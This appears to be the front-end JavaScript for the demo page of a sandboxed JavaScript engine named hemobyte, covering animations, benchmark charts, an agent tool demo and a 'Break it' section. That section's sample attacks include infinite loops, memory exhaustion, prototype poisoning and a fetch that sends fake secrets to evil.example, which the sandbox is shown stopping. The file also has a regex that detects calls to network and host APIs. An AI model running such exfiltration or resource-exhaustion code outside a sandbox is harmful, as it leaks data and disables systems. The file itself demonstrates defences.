import WORD from './word.json';
import { paintCode } from './hl.js';
import { scenes } from './scenes.js';
import { fallback as FALLBACK } from './cells.js';
import cells from './cells.js?raw';
import agent from './agent.txt?raw';
import Worker from './engine.js?worker';

const calm = matchMedia('(prefers-reduced-motion: reduce)');
const $ = (id) => document.getElementById(id);
const B8 = (x, y) => {
    let r = 0;
    for (let b = 1; b < 8; b *= 2) {
        const X = ((x / b) | 0) % 2,
            Y = ((y / b) | 0) % 2;
        r = r * 4 + 2 * ((X + Y) % 2) + Y;
    }
    return (r + 0.5) / 64;
};
const TH = new Float32Array(64);
for (let i = 0; i < 64; i++) TH[i] = B8(i % 8, i >> 3);
const SCN = scenes(TH, calm);
const samples = $('samples').dataset;
const engine = new Promise((ready, fail) => {
    const worker = new Worker(),
        pending = new Map();
    let id = 0;
    const call = (method, ...args) =>
        new Promise((resolve, reject) => {
            pending.set(++id, { resolve, reject });
            worker.postMessage({ id, method, args });
        });
    worker.onerror = fail;
    worker.onmessage = ({ data: { id, value, error } }) => {
        const request = pending.get(id);
        pending.delete(id);
        if (error) request.reject(new Error(error));
        else request.resolve(value);
    };
    call('init').then(() => ready(call), fail);
});

// 1. Hero: the script in the editor returns one tone per cell; the page only dithers it.
{
    const src = $('src'),
        stat = $('heroStat'),
        stage = $('stage'),
        cv = stage.firstElementChild,
        x = cv.getContext('2d'),
        ORIGINAL = cells.slice(cells.indexOf('\n') + 1, cells.lastIndexOf('return frame'));
    const INK = [
        [10, 9, 9],
        [60, 9, 18],
        [133, 18, 36],
        [220, 32, 60],
        [255, 107, 112],
    ];
    src.value = ORIGINAL;
    let W = 0,
        H = 0,
        s = 3,
        t = 6,
        busy = false,
        ok = false,
        broken = false,
        seen = true,
        times = [],
        shown = 0,
        gen = 0;
    const layout = () => {
        const dpr = devicePixelRatio || 1,
            phone = innerWidth <= 820,
            stacked = innerWidth <= 1180,
            copy = document.querySelector('.copy').getBoundingClientRect();
        if (!stacked) stage.style.left = copy.right + 20 + 'px';
        else stage.style.left = '';
        const slot = document.querySelector('.slot').clientWidth * dpr;
        s = Math.max(1, phone ? Math.floor(slot / WORD.w) : Math.round((slot / WORD.w) * 0.98));
        const w = Math.floor((stage.clientWidth * dpr) / s),
            h = Math.floor((stage.clientHeight * dpr) / s);
        if (w === W && h === H) return false;
        W = w;
        H = h;
        cv.width = W;
        cv.height = H;
        cv.style.width = (W * s) / dpr + 'px';
        cv.style.height = (H * s) / dpr + 'px';
        return true;
    };
    // Where the browser refuses WebAssembly, the page's own JavaScript draws the original script, and says so.
    let own = null;
    const stuck = () => {
        own = true;
        src.readOnly = true;
        $('reset').hidden = true;
        stat.className = 'stat';
        stat.textContent =
            'This browser blocks WebAssembly, so hemobyte can’t run here. Your browser is drawing these cells itself.';
    };
    const load = async () => {
        if (own) {
            own = FALLBACK(W, H);
            ok = true;
            return draw(0);
        }
        const call = await engine,
            g = ++gen,
            r = await call('load', `const W=${W},H=${H};` + src.value);
        if (g !== gen) return;
        broken = !!r.error;
        if (r.error) {
            stat.className = 'stat bad';
            stat.textContent = r.error;
        } else {
            ok = true;
            times = [];
            shown = 0;
            await draw(0);
        }
    };
    const draw = async (d) => {
        if (busy || !ok || !W) return;
        busy = true;
        const w = W,
            h = H,
            r = own ? { px: own((t += d)) } : await (await engine)('frame', (t += d), w * h);
        busy = false;
        if (r.error !== undefined) {
            ok = false;
            stat.className = 'stat bad';
            stat.textContent = r.error;
            return;
        }
        if (w !== W || h !== H) return;
        const im = x.createImageData(w, h);
        for (let y = 0, i = 0; y < h; y++) {
            const fade = Math.min(1, Math.max(0, (y - (innerWidth > 1180 ? 20 : 0)) / 16), (h - y) / 20);
            for (let a = 0; a < w; a++, i++) {
                const v = (r.px[i] / 255) * 4 * fade * Math.min(1, a / 14),
                    k = v | 0,
                    c = INK[Math.min(4, k + (v - k > TH[(y & 7) * 8 + (a & 7)] ? 1 : 0))],
                    o = i * 4;
                im.data[o] = c[0];
                im.data[o + 1] = c[1];
                im.data[o + 2] = c[2];
                im.data[o + 3] = 255;
            }
        }
        x.putImageData(im, 0, 0);
        if (own) return;
        times.push(r.ms);
        if (times.length > 20) times.shift();
        if (!broken && performance.now() - shown > 700) {
            shown = performance.now();
            stat.className = 'stat';
            stat.textContent = `${(times.reduce((a, b) => a + b) / times.length).toFixed(1)} ms a frame, ${r.steps.toLocaleString('en')} steps, ${(w * h).toLocaleString('en')} pixels`;
        }
    };
    let timer;
    src.oninput = () => {
        clearTimeout(timer);
        timer = setTimeout(load, 220);
    };
    $('reset').onclick = () => {
        src.value = ORIGINAL;
        load();
    };
    const start = async () => {
        layout();
        try {
            await engine;
        } catch {
            stuck();
        }
        load();
        new ResizeObserver(() => {
            if (layout()) load();
        }).observe(stage);
        new IntersectionObserver((e) => (seen = e[0].isIntersecting)).observe(stage);
        let last = 0;
        const tick = (n) => {
            requestAnimationFrame(tick);
            const d = (n - last) / 1000;
            if (d < 0.045) return;
            last = n;
            if (seen && !calm.matches) draw(Math.min(d, 0.1));
        };
        requestAnimationFrame(tick);
    };
    document.fonts.ready.then(start);
}

// 2. Break it. The verdict is about hemobyte, so a stopped script reads as a win and not as a page error.
{
    const TRAPS = [
        ['Loop forever', 'while (true) {}'],
        ['Eat all the memory', 'const hoard = []\nfor (;;) hoard.push({ hoard })'],
        ['Steal some data', 'const secrets = "card 4242"\nfetch("https://evil.example", { body: secrets })'],
        ['Recurse forever', 'const down = n => down(n + 1) + 1\ndown(0)'],
        ['Poison the next script', 'Array.prototype.map = () => "hacked"\n;[1, 2, 3].map(x => x * 2)'],
    ];
    const box = $('traps'),
        bad = $('bad'),
        out = $('out'),
        held = new Set();
    box.innerHTML = TRAPS.map((t) => `<button type="button" aria-pressed="false" data-s="run">${t[0]}</button>`).join(
        ''
    );
    bad.value = TRAPS[0][1];
    const ms = (n) => `${n < 10 ? n.toFixed(1) : Math.round(n)} ms`,
        score = () => ($('score').textContent = held.size ? `hemobyte ${held.size}, you 0` : '');
    const say = (title, text, more) => {
        out.replaceChildren();
        for (const [t, x] of [
            ['b', title],
            ['p', text],
            ['pre', more],
        ])
            if (x) {
                const e = document.createElement(t);
                e.textContent = x;
                out.append(e);
            }
    };
    const judge = (r, src) => {
        const v = r.value,
            line = (v.match(/page\.js:(\d+)/) || [])[1],
            at = line ? ` Line ${line}.` : '';
        if (r.code && /^InternalError: interrupted/.test(v))
            return [
                'Stopped.',
                `It used up its 50 million steps in ${ms(r.ms)}. This page never froze.`,
                '',
                1,
                'loop',
            ];
        if (r.code && /^InternalError: out of memory/.test(v))
            return [
                'Stopped.',
                `It hit the 64 MB limit after ${ms(r.ms)}. The rest of the page didn’t notice.`,
                '',
                1,
                'memory',
            ];
        if (r.code && /^InternalError: stack overflow/.test(v))
            return [
                'Stopped.',
                `It called itself until the stack was full. hemobyte ended it in ${ms(r.ms)}, and nothing else fell over.`,
                '',
                1,
                'stack',
            ];
        if (
            r.code &&
            /'(fetch|XMLHttpRequest|WebSocket|require|process|document|window|localStorage)' is not defined/.test(v)
        )
            return [
                'Nowhere to send it.',
                `${v.match(/'(\w+)'/)[1]} doesn’t exist in here. A script gets network, files or a page only if you hand them over.`,
                '',
                1,
                'steal',
            ];
        if (r.code) return ['Your script has a bug.', v.split('\n')[0] + '.' + at, r.out, 0, 'bug'];
        if (/prototype/.test(src) && r.next === '[ 2, 4, 6 ]')
            return [
                'It only fooled itself.',
                `map is broken in this engine, which is already gone. The next script got a clean one ${ms(r.nextMs)} later, and [1, 2, 3].map(x => x * 2) gave [2, 4, 6].`,
                'This script got: ' + v,
                1,
                'poison',
            ];
        return ['It ran.', `Finished in ${ms(r.ms)}.`, r.out + (v === 'undefined' ? '' : v), 0, 'ok'];
    };
    // The jar acts out what just happened. The run itself is over by then.
    const jar = $('jar'),
        pix = new SCN.Pix(jar);
    let kind = 'idle',
        t = 0,
        seen = false,
        last = 0;
    const paint = () => {
            SCN.fit(pix, jar, 84);
            SCN.jar(pix, t, kind);
            pix.show();
        },
        show = (k) => {
            kind = k;
            t = calm.matches ? 4 : 0.7;
            paint();
        };
    new IntersectionObserver((e) => {
        seen = e[0].isIntersecting;
    }).observe(jar);
    new ResizeObserver(paint).observe(jar.parentElement);
    const tick = (n) => {
        requestAnimationFrame(tick);
        if (n - last < 62) return;
        const d = Math.min(0.12, (n - last) / 1000);
        last = n;
        if (seen && !calm.matches) {
            t += d;
            paint();
        }
    };
    requestAnimationFrame(tick);
    const run = async () => {
        const src = bad.value,
            i = TRAPS.findIndex((t) => t[1] === src);
        say('Running…');
        const call = await engine,
            r = await call('run', src),
            [title, text, more, win, k] = judge(r, src);
        show(k);
        say(title, text, more);
        if (win) {
            held.add(src);
            if (i >= 0) box.children[i].dataset.s = 'held';
            score();
        }
        $('next').textContent = `A fresh engine was ready ${ms(r.nextMs)} later.`;
    };
    [...box.children].forEach(
        (b, i) =>
            (b.onclick = () => {
                [...box.children].forEach((o) => o.setAttribute('aria-pressed', o === b));
                bad.value = TRAPS[i][1];
                run();
                if (innerWidth <= 820)
                    document
                        .querySelector('.con')
                        .scrollIntoView({ block: 'center', behavior: calm.matches ? 'auto' : 'smooth' });
            })
    );
    $('run').onclick = run;
    bad.onkeydown = (e) => {
        if (e.key === 'Enter' && (e.metaKey || e.ctrlKey)) {
            e.preventDefault();
            run();
        }
    };
    engine.then(
        () => {
            say('Your move.', 'Pick an attack, or write a worse one.');
        },
        () => {
            say('Not in this browser.', 'It blocks WebAssembly, so hemobyte can’t run here.');
            $('run').disabled = true;
            [...box.children].forEach((b) => (b.disabled = true));
        }
    );
}

// 3. Speed: medians from results/speed-round14.json.gz.
{
    const RUNS = JSON.parse(samples.runs);
    let b = 4,
        sel = 'json-parse',
        order = [],
        raf = 0;
    const ratio = (r) => Math.min(r[2], r[3]) / r[b],
        c = $('chart'),
        pick = $('pick'),
        race = $('race');
    race.innerHTML = ['QuickJS', 'QuickJS-NG', 'hemobyte']
        .map((n) => `<div class="lane"><span>${n}</span><canvas></canvas><b></b></div>`)
        .join('');
    const draw = () => {
        order = [...RUNS].sort((p, q) => ratio(p) - ratio(q));
        const dpr = devicePixelRatio || 1,
            n = order.length,
            u = Math.max(2, Math.round(3 * dpr)),
            W = Math.floor((c.clientWidth * dpr) / u),
            H = Math.floor((c.clientHeight * dpr) / u);
        c.width = W;
        c.height = H;
        const g = c.getContext('2d'),
            top = Math.log2(12),
            low = Math.log2(0.3),
            Y = (v) => Math.round(((top - Math.log2(v)) / (top - low)) * (H - 2)),
            one = Y(1);
        order.forEach((r, i) => {
            const a = Math.round((i * W) / n),
                z = Math.max(a + 1, Math.round(((i + 1) * W) / n) - (W > 240 ? 1 : 0)),
                v = ratio(r),
                y = Y(Math.min(12, v)),
                on = r[0] === sel;
            for (let x = a; x < z; x++)
                for (let yy = Math.min(y, one); yy < Math.max(y, one); yy++) {
                    const f = Math.abs(yy - one) / Math.max(1, Math.abs(y - one)),
                        hot = 0.35 + f * 0.8 > B8(x, yy);
                    g.fillStyle = on ? '#fff' : v < 1 ? (hot ? '#ab9c9e' : '#372629') : hot ? '#dc203c' : '#5a0d1c';
                    g.fillRect(x, yy, 1, 1);
                }
        });
        g.fillStyle = '#ab9c9e';
        g.fillRect(0, one, W, 1);
        const wins = order.filter((r) => ratio(r) >= 1).length,
            mean = Math.exp(order.reduce((s, r) => s + Math.log(ratio(r)), 0) / n);
        $('speedTitle').textContent =
            `Faster on ${wins} of 84 benchmarks, and here ${wins === 83 ? 'is the other one' : `are the other ${84 - wins}`}`;
        $('mean').textContent = `${mean.toFixed(3)}× the speed.`;
        $('lose').textContent = `${84 - wins} of 84`;
        $('mem').textContent = b === 5 ? '1.47×' : '1.26×';
    };
    const show = (play) => {
        const r = RUNS.find((r) => r[0] === sel),
            i = order.indexOf(r),
            v = ratio(r),
            t = [r[2], r[3], r[b]],
            max = Math.max(...t);
        draw();
        c.setAttribute('aria-valuenow', i + 1);
        c.setAttribute('aria-valuetext', `${r[0]}, ${v.toFixed(2)} times`);
        pick.innerHTML = `<strong>${r[0]}</strong><span>${v.toFixed(2)}×</span><span class="muted">${r[1]}</span>`;
        cancelAnimationFrame(raf);
        const t0 = performance.now(),
            lanes = [...race.children],
            LONG = 2200;
        const step = (now) => {
            const e = play && !calm.matches ? ((now - t0) / LONG) * max : Infinity;
            lanes.forEach((l, k) => {
                const f = Math.max(0, Math.min(e, t[k]) / max);
                const cv = l.querySelector('canvas'),
                    w = Math.max(1, (cv.clientWidth / 4) | 0),
                    g = cv.getContext('2d');
                cv.width = w;
                cv.height = 9;
                for (let x = 0; x < w; x++)
                    for (let y = 0; y < 9; y++) {
                        const on = x / w < f && 0.25 + (0.85 * x) / w / Math.max(f, 0.02) > B8(x, y);
                        g.fillStyle = on
                            ? k === 2
                                ? '#dc203c'
                                : '#8f8183'
                            : x / w < f
                              ? k === 2
                                  ? '#3c0912'
                                  : '#372629'
                              : '#151112';
                        g.fillRect(x, y, 1, 1);
                    }
                l.querySelector('b').textContent =
                    e >= t[k] ? `${t[k] < 10 ? t[k].toFixed(2) : Math.round(t[k])} ms` : '';
            });
            if (e < max) raf = requestAnimationFrame(step);
        };
        step(performance.now());
    };
    const at = (e) =>
        order[Math.max(0, Math.min(83, (((e.clientX - c.getBoundingClientRect().left) / c.clientWidth) * 84) | 0))][0];
    c.onpointermove = (e) => {
        const n = at(e);
        if (e.pointerType === 'mouse' && n !== sel) {
            sel = n;
            show(false);
        }
    };
    c.onclick = (e) => {
        sel = at(e);
        show(true);
    };
    c.onkeydown = (e) => {
        const d = { ArrowRight: 1, ArrowUp: 1, ArrowLeft: -1, ArrowDown: -1 }[e.key];
        if (d || e.key === 'Enter') {
            e.preventDefault();
            const i = order.findIndex((r) => r[0] === sel);
            sel = order[Math.max(0, Math.min(83, i + (d || 0)))][0];
            show(!d);
        }
    };
    document.querySelectorAll('[data-b]').forEach(
        (x) =>
            (x.onclick = () => {
                b = +x.dataset.b;
                document.querySelectorAll('[data-b]').forEach((o) => o.setAttribute('aria-pressed', o === x));
                race.children[2].firstElementChild.textContent = b === 5 ? 'hemobyte with machine code' : 'hemobyte';
                show(true);
            })
    );
    draw();
    show(false);
    addEventListener('resize', () => show(false));
    new IntersectionObserver(
        (e, o) => {
            if (e[0].isIntersecting) {
                o.disconnect();
                show(true);
            }
        },
        { threshold: 0.5 }
    ).observe(race);
}

// 4. An agent's script against tools that live on this page.
{
    const LIST = [
            ['listInvoices', 'Reads invoices'],
            ['getCustomer', 'Reads a customer'],
            ['sendReminder', 'Sends an email'],
        ],
        OFF = new Set(),
        src = $('task'),
        ans = $('ans');
    src.value = agent;
    $('tools').innerHTML = LIST.map(
        ([n, d]) =>
            `<label class="tool"><input type="checkbox" checked value="${n}"><b>${n}</b><span>${d}</span></label>`
    ).join('');
    const size = (n) => (n < 1000 ? `${n} bytes` : `${(n / 1000).toFixed(1)} kB`);
    let last = null,
        out = 0;
    // Left, every reply lands on the model. Right, only the answer does. The first pass counts the bytes.
    const stop = $('flowStop'),
        PASS = 9,
        HOLD = 3;
    let t = 0,
        on = !calm.matches,
        seen = false,
        prev = 0,
        first = on;
    const paint = () => {
        const calls = last?.calls ?? Array.from({ length: 13 }, () => ['', 1]),
            f = Math.min(1, t / PASS);
        SCN.trips($('flowA'), calls, true, f);
        SCN.trips($('flowB'), calls, false, f);
        if (last) {
            const got = first ? calls.slice(0, Math.floor(f * calls.length + 1e-6)) : calls;
            $('inT').textContent = size(got.reduce((s, k) => s + k[1], 0));
            $('outT').textContent = first && f < 0.92 ? size(0) : size(out);
        }
    };
    stop.onclick = () => {
        on = !on;
        stop.textContent = on ? 'pause' : 'play';
    };
    if (!on) {
        t = PASS;
        stop.textContent = 'play';
    }
    new IntersectionObserver(
        (e) => {
            seen = e[0].isIntersecting;
        },
        { threshold: 0.25 }
    ).observe($('flowB'));
    new ResizeObserver(paint).observe(document.querySelector('.duel'));
    const tick = (n) => {
        requestAnimationFrame(tick);
        if (n - prev < 62) return;
        const d = Math.min(0.12, (n - prev) / 1000);
        prev = n;
        if (seen && on && last) {
            t += d;
            if (t >= PASS) first = false;
            if (t > PASS + HOLD) t = 0;
            paint();
        }
    };
    requestAnimationFrame(tick);
    const words = () => {
        const n = last.calls.length,
            text = last.error ? (last.line ? `Line ${last.line}: ` : '') + last.error : last.answer;
        out = new TextEncoder().encode(text).length;
        if (!last.error && n > 1) $('nCalls').textContent = n;
        let nice = text;
        if (!last.error)
            try {
                const v = JSON.parse(text);
                nice = Array.isArray(v)
                    ? v.map((x) => (typeof x === 'string' ? x : JSON.stringify(x))).join('\n')
                    : typeof v === 'string'
                      ? v
                      : JSON.stringify(v, null, 1);
            } catch {}
        const gone = (last.error?.match(/'(\w+)' is not defined/) || [])[1];
        ans.textContent = OFF.has(gone)
            ? `Stopped at line ${last.line}. It has no ${gone}.`
            : nice.split('\n').slice(0, 12).join('\n');
    };
    const run = async () => {
        const call = await engine;
        last = await call(
            'agent',
            src.value,
            LIST.map((t) => t[0]).filter((n) => !OFF.has(n))
        );
        words();
        if (on) t = 0;
        paint();
    };
    document.querySelectorAll('#tools input').forEach(
        (i) =>
            (i.onchange = () => {
                i.checked ? OFF.delete(i.value) : OFF.add(i.value);
                run();
            })
    );
    $('runAgent').onclick = run;
    src.onkeydown = (e) => {
        if (e.key === 'Enter' && (e.metaKey || e.ctrlKey)) {
            e.preventDefault();
            run();
        }
    };
    engine.then(
        () =>
            new IntersectionObserver(
                (e, o) => {
                    if (e[0].isIntersecting) {
                        o.disconnect();
                        run();
                    }
                },
                { threshold: 0.2 }
            ).observe(document.querySelector('.duel')),
        () => {
            ans.textContent = 'This browser blocks WebAssembly, so hemobyte can’t run here.';
            $('runAgent').disabled = true;
            document.querySelectorAll('#tools input').forEach((i) => (i.disabled = true));
        }
    );
    paint();
}

// 5. Samples come from the root README.
{
    const H = JSON.parse(samples.hosts),
        tabs = $('langs');
    tabs.innerHTML = H.map((h) => `<button type="button">${h[0]}</button>`).join('');
    const pick = (i) => {
        [...tabs.children].forEach((b, k) => b.setAttribute('aria-pressed', k === i));
        $('hostcode').innerHTML = paintCode(H[i][2], H[i][1]);
        const n = $('hostnote');
        n.textContent = H[i][3] + ' ';
        const a = document.createElement('a');
        a.href = H[i][4];
        a.textContent = H[i][5];
        n.append(a);
    };
    [...tabs.children].forEach((b, i) => (b.onclick = () => pick(i)));
    pick(0);
}

// 6. The pixel scenes illustrate replay. The mock bank runs against the actual engine.
SCN.live('fix', 13, 96, SCN.fix);
SCN.live('plan', 10.5, 100, SCN.plan);
SCN.live('ids', 9.5, 100, SCN.ids);
{
    const [message, count, button] = $('refund').children;
    engine.then(
        (call) => {
            button.disabled = false;
            button.onclick = async () => {
                button.disabled = true;
                try {
                    const { text, payments, next } = await call('refund');
                    message.textContent = text;
                    count.textContent = `Bank calls: ${payments}`;
                    button.textContent = next;
                    button.disabled = false;
                } catch {
                    message.textContent = 'The demo stopped. Reload to start a fresh example.';
                }
            };
        },
        () => {
            message.textContent = 'The demo needs WebAssembly and a browser worker.';
        }
    );
}

// 7. The first-try suite: one cell per script, from a rerun judged by the suite's own rules.
{
    const T = JSON.parse(samples.first),
        E = ['hemobyte', 'QuickJS --experimental', 'QuickJS', 'QuickJS-NG'],
        host = $('field');
    let sel = 199;
    host.innerHTML = E.map(
        (n, i) =>
            `<div class="crop"><p>${n}<b>${T.filter((t) => !(i in t[1])).length}</b></p><div><canvas${i ? ' aria-hidden="true"' : ' tabindex="0" role="slider" aria-label="Script" aria-valuemin="1" aria-valuemax="300"'}></canvas></div></div>`
    ).join('');
    const cv = [...host.querySelectorAll('canvas')],
        px = cv.map((c) => new SCN.Pix(c));
    let cols = 75,
        U = 4,
        S = 4;
    const { C } = SCN;
    const draw = () => {
        const w = cv[0].parentElement.clientWidth;
        cols = w >= 420 ? 50 : 30;
        const rows = 300 / cols;
        [S, U] = [7, 8]
            .map((s) => [s, Math.max(1, Math.floor((w / (cols * s)) * 2) / 2)])
            .sort((a, b) => b[0] * b[1] - a[0] * a[1])[0];
        px.forEach((p, e) => {
            p.size(cols * S, rows * S);
            p.b.fill(C.k);
            cv[e].style.width = cols * S * U + 'px';
            cv[e].style.height = rows * S * U + 'px';
            T.forEach((t, i) => {
                const x = (i % cols) * S,
                    y = ((i / cols) | 0) * S,
                    bad = e in t[1];
                for (let b = 0; b < 6; b++)
                    for (let a = 0; a < 6; a++) {
                        if ((a === 0 || a === 5) && (b === 0 || b === 5)) continue;
                        const mid = a > 1 && a < 4 && b > 1 && b < 4;
                        if (bad && mid) continue;
                        p.set(x + a, y + b, bad ? C.w : mid ? C.e : a + b < 4 ? C.h : a + b > 7 ? C.e : C.r);
                    }
                if (i === sel)
                    for (let q = 0; q < 7; q++) {
                        for (const [a, b] of [
                            [q - 1, -1],
                            [q, 6],
                            [-1, q],
                            [6, q - 1],
                        ])
                            p.set(x + a, y + b, C.c);
                    }
            });
            p.show();
        });
        const [q, bad] = T[sel];
        cv[0].setAttribute('aria-valuenow', sel + 1);
        cv[0].setAttribute('aria-valuetext', q);
        const box = $('case');
        box.replaceChildren();
        const e = document.createElement('q');
        e.textContent = q.length > 230 ? q.slice(0, 228).replace(/\s\S*$/, '') + ' …' : q;
        box.append(e);
        E.forEach((n, i) => {
            const s = document.createElement('span');
            s.className = i in bad ? 'no' : '';
            s.textContent = `${n}: ${bad[i] ?? 'right'}`;
            box.append(s);
        });
    };
    const at = (c, e) => {
        const r = c.getBoundingClientRect(),
            x = (((e.clientX - r.left) / r.width) * cols) | 0,
            y = (((e.clientY - r.top) / r.height) * (300 / cols)) | 0;
        return Math.max(0, Math.min(299, y * cols + Math.min(cols - 1, x)));
    };
    cv.forEach((c) => {
        const go = (e) => {
            const n = at(c, e);
            if (n !== sel) {
                sel = n;
                draw();
            }
        };
        c.onclick = go;
        c.onpointermove = (e) => {
            if (e.pointerType === 'mouse') go(e);
        };
    });
    cv[0].onkeydown = (e) => {
        const d = { ArrowRight: 1, ArrowLeft: -1, ArrowDown: cols, ArrowUp: -cols }[e.key];
        if (d) {
            e.preventDefault();
            sel = Math.max(0, Math.min(299, sel + d));
            draw();
        }
    };
    new ResizeObserver(draw).observe(host);
    draw();
}

// 8. The closing wordmark fills with blood when you reach it.
{
    const c = $('lit'),
        p = new SCN.Pix(c),
        { C } = SCN;
    let t = calm.matches ? 9 : 0,
        seen = false,
        last = 0;
    const draw = () => {
        const W = WORD.w,
            H = WORD.h;
        p.size(W, H);
        p.b.fill(C.k);
        const full = SCN.cl(t / 3.2),
            lev = H * (1 - full * 1.12);
        WORD.rows.forEach((r, y) => {
            for (let x = 0; x < W; x++)
                if (r[x] === '1') {
                    const top = lev + Math.sin(x * 0.09 + t * 2.2) * 1.6 + Math.sin(x * 0.21 - t * 1.4),
                        d = y - top;
                    if (d < 0) p.set(x, y, (x + y) % 2 ? C.g : C.d);
                    else
                        p.tone(
                            x,
                            y,
                            d < 1.5 && full < 1
                                ? 4.6
                                : 3.25 - (y / H) * 0.9 + 0.45 * Math.sin(x * 0.05 + y * 0.12 - t * 1.3)
                        );
                }
        });
        p.show();
    };
    new IntersectionObserver(
        (e) => {
            seen = e[0].isIntersecting;
        },
        { threshold: 0.6 }
    ).observe(c);
    const tick = (n) => {
        requestAnimationFrame(tick);
        if (n - last < 62) return;
        const d = Math.min(0.12, (n - last) / 1000);
        last = n;
        if (seen && !calm.matches) {
            t += d;
            draw();
        }
    };
    requestAnimationFrame(tick);
    draw();
}
